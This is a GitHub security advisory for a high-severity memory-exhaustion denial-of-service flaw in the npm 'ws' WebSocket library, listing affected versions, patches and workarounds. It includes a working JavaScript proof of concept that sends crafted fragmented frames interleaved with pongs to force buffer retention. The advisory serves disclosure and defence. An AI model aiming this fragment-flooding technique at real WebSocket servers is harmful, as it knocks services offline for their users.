---
id: "ghsa-rx28-c24h-x234"
title: "GHSA-rx28-c24h-x234: ws: Memory exhaustion DoS via retained backing buffers"
aliases:
  - "GHSA-rx28-c24h-x234"
  - "CVE-2026-162253"
order: 79738769
ghsa:
  id: "GHSA-rx28-c24h-x234"
  severity: "HIGH"
  published: "2026-12-30T21:10:48Z"
  modified: "2026-12-30T21:10:50Z"
  ecosystems:
    - "npm"
  packages:
    - "ws"
  cwes:
    - "CWE-400"
    - "CWE-770"
---

# GHSA-rx28-c24h-x234: ws: Memory exhaustion DoS via retained backing buffers

| Field | Value |
| --- | --- |
| Advisory | GHSA-rx28-c24h-x234 |
| Aliases | CVE-2026-162253 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html), [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-30T21:10:48Z |
| Modified | 2026-12-30T21:10:50Z |
| Reviewed by GitHub | 2026-12-30T21:10:48Z |
| Published by NVD | 2026-12-29T22:19:38Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | ws | introduced 0, fixed 5.2.9 |  |
| npm | ws | introduced 6.0.0, fixed 6.2.8 |  |
| npm | ws | introduced 7.0.0, fixed 7.5.15 |  |
| npm | ws | introduced 8.0.0, fixed 8.23.2 |  |

## Details

##### Impact

A peer can send an incomplete message in fragments and force the other peer to retain a larger backing buffer for each fragment, of which only a few bytes count toward `maxPayload`, keeping those buffers alive until the message completes or memory is exhausted.

##### Proof of concept

```js
import http from 'node:http';
import { WebSocketServer } from 'ws';

const maxFragments = 16 * 1024;

const wss = new WebSocketServer({
  maxPayload: maxFragments,
  maxFragments,
  port: 0
});

wss.on('connection', function (ws) {
  ws.on('error', console.error);

  let pongCount = 0;

  ws.on('pong', function () {
    if (++pongCount === 500 * maxFragments) {
      setInterval(function () {
        console.log(
          'ArrayBuffer memory usage (MiB): %d',
          Math.round(process.memoryUsage().arrayBuffers / 1048576)
        );
      }, 1000);
    }
  });
});

wss.on('listening', function () {
  const request = http.request({
    port: wss.address().port,
    headers: {
      Connection: 'Upgrade',
      Upgrade: 'websocket',
      'Sec-WebSocket-Key': 'dGhlIHNhbXBsZSBub25jZQ==',
      'Sec-WebSocket-Version': 13
    }
  });

  request.on('upgrade', function (response, socket) {
    const pong = Buffer.concat([
      Buffer.from('8afd00000000', 'hex'),
      Buffer.alloc(125)
    ]);
    const pongs = new Array(500).fill(pong);

    // Chunks made of a 1-byte non-final fragment followed by 500 pongs, so
    // that the fragment is a view into a buffer of about 64 KiB.
    const firstChunk = Buffer.concat([
      Buffer.from('02810000000061', 'hex'),
      ...pongs
    ]);
    const nextChunk = Buffer.concat([
      Buffer.from('00810000000061', 'hex'),
      ...pongs
    ]);

    let i = 0;

    function write() {
      while (i < maxFragments) {
        const chunk = i++ === 0 ? firstChunk : nextChunk;
        if (!socket.write(chunk)) break;
      }
    }

    socket.on('drain', write);
    write();
  });

  request.end();
});
```

##### Patches

The vulnerability was fixed in ws@8.23.2 (https://github.com/websockets/ws/commit/31df89f3af335bf9aab5e93e01d953fd34a34992) and backported to ws@7.5.15 (https://github.com/websockets/ws/commit/57a187f6d09e28849df57193ae3b607fea1958a8), ws@6.2.8 (https://github.com/websockets/ws/commit/323423bb1101a2eeb50c16aec46ce1487f4d590a), and ws@5.2.9 (https://github.com/websockets/ws/commit/2ae4ecea981b9e9be2c9e09aee87876878b08663).

##### Workarounds

Use the `maxFragments` option when possible to limit message fragmentation. Do not set it to `0`, as this removes the limit entirely.

##### Credits

The vulnerability was responsibly disclosed by:

- [陳昱昇（YuSheng Chen)](https://github.com/samuel871211)
- [Chris Purcell (L3Digital LLC)](https://github.com/chrisdpurcell)

## References

- WEB: <https://github.com/websockets/ws/security/advisories/GHSA-rx28-c24h-x234>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-162253>
- WEB: <https://github.com/websockets/ws/commit/2ae4ecea981b9e9be2c9e09aee87876878b08663>
- WEB: <https://github.com/websockets/ws/commit/31df89f3af335bf9aab5e93e01d953fd34a34992>
- WEB: <https://github.com/websockets/ws/commit/323423bb1101a2eeb50c16aec46ce1487f4d590a>
- WEB: <https://github.com/websockets/ws/commit/57a187f6d09e28849df57193ae3b607fea1958a8>
- PACKAGE: <https://github.com/websockets/ws>
- WEB: <https://github.com/websockets/ws/releases/tag/5.2.9>
- WEB: <https://github.com/websockets/ws/releases/tag/6.2.8>
- WEB: <https://github.com/websockets/ws/releases/tag/7.5.15>
- WEB: <https://github.com/websockets/ws/releases/tag/8.23.2>
